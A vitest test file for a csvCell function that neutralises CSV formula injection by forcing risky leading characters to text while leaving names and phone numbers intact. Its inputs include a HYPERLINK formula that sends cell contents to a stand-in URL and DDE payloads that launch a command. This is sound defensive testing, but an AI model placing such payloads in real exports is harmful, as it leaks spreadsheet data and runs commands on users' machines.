import { describe, expect, it } from "vitest"
import { csvCell } from "@/lib/csv/csv-cell"

describe("csvCell", () => {
    it("a name that would run as a formula is written as text", () => {
        expect(csvCell('=HYPERLINK("https://x/?"&C2,"open")')).toBe(`"'=HYPERLINK(""https://x/?""&C2,""open"")"`)
        for (const lead of ["=1+1", "+cmd|'/c calc'!A0", "-2+3+cmd|' /C calc'!A0", "@SUM(A1)", "\t=1"]) expect(csvCell(lead)).toMatch(/^"'/)
    })
    it("ordinary values, phone numbers included, are unchanged", () => {
        expect(csvCell("Μαρία «Μ» Παπαδοπούλου")).toBe('"Μαρία «Μ» Παπαδοπούλου"')
        expect(csvCell("+30 210 000 0000")).toBe('"+30 210 000 0000"')
        expect(csvCell(3)).toBe('"3"')
        expect(csvCell(null)).toBe('""')
    })
})
